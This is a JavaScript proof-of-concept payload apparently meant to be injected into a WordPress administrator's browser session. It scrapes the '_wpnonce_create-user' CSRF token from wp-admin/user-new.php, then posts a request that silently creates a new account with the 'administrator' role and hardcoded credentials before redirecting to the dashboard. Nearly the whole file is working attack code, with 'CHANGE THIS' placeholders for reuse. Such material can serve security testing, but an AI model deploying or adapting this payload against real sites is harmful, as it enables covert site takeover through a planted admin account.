function displayLogMsg(inputLogMsg) {
  function formatTime(inputTimeDigit, inputTotalDigits) {
    return String(inputTimeDigit).padStart(inputTotalDigits, 0);
  }
  let currentTime = new Date();
  let currentTimeHr = formatTime(currentTime.getHours(), 2);
  let currentTimeMin = formatTime(currentTime.getMinutes(), 2);
  let currentTimeSec = formatTime(currentTime.getSeconds(), 2);
  let currentTimeMsec = formatTime(currentTime.getMilliseconds(), 3);
  console.log('[' + `${currentTimeHr}:${currentTimeMin}:${currentTimeSec}.${currentTimeMsec}` + '] ' + inputLogMsg);
}
// STEP 1 - REMOVE UNREQUIRED HTML ELEMENTS FROM DOM (E.G. COOKIE CONSENT POPUP)
async function checkDom() {
  displayLogMsg('DOM ELEMENTS DELETED');
  return;
}
// STEP 2 - PREPARE EXPLOITATION CONTEXT (E.G. (RE)CONFIGURE COOKIES)
async function startPoc() {
  displayLogMsg('STARTING POC');
  return;
}
// STEP 3 - EXECUTE PAYLOAD (HIGH-LEVEL OVERVIEW)
async function executePayload() {
  // GET TOKENS (CSRF)
  return await getTokens(wordpressUriPathNewUser)
    .then(result => {
      displayLogMsg('_wpnonce_create-user token: ' + wpnonceCreateUserToken);
      // SEND REQUEST - CREATE NEW USER ACCOUNT
      createNewUserAccount(wpnonceCreateUserToken);
    });
}
async function getTokens(inputUri) {
  return await getReponseBody(inputUri)
    .then(responseBody => {
      wpnonceCreateUserToken = responseBody.match(/_wpnonce_create-user" value="([^"]*?)"/)[1];
    });
}
async function getReponseBody(inputUri) {
  return await fetch(inputUri)
    .then(response => response.text());
}
async function createNewUserAccount(inputWpnonceCreateUserToken) {
  const requestBodyData = new URLSearchParams({
    'action': 'createuser',
    '_wpnonce_create-user': inputWpnonceCreateUserToken,
    'user_login': newAccountUsername,
    'email': newAccountEmail,
    'pass1': newAccountPassword,
    'pass2': newAccountPassword,
    'role': 'administrator'
  });
  displayLogMsg('SENDING REQUEST (CREATE NEW USER ACCOUNT)');
  fetch(wordpressUriPathNewUser, {
    method: 'POST',
    body: requestBodyData
  })
    .then(response => response.text().then(data => {
      displayLogMsg('   RESPONSE: ' + response.status);
      window.location.replace(wordpressUriPathDashboard);
    }));
}
// HARDCODED VALUES
const newAccountUsername = 'pocuser';               // !!! CHANGE THIS !!!
const newAccountPassword = 'M4oslW1mQlm9cLGXyVba';  // !!! CHANGE THIS !!!
const newAccountEmail = 'pocuser@pocuser.localhost';// !!! CHANGE THIS !!!
const wordpressUriPathWebRoot = '/';                // !!! CHANGE THIS !!!
const wordpressUriPathNewUser = wordpressUriPathWebRoot + 'wp-admin/user-new.php';
const wordpressUriPathDashboard = wordpressUriPathWebRoot + 'wp-admin/index.php';
// START
checkDom()
  .then(result => startPoc())
  .then(result => executePayload());
// EoF
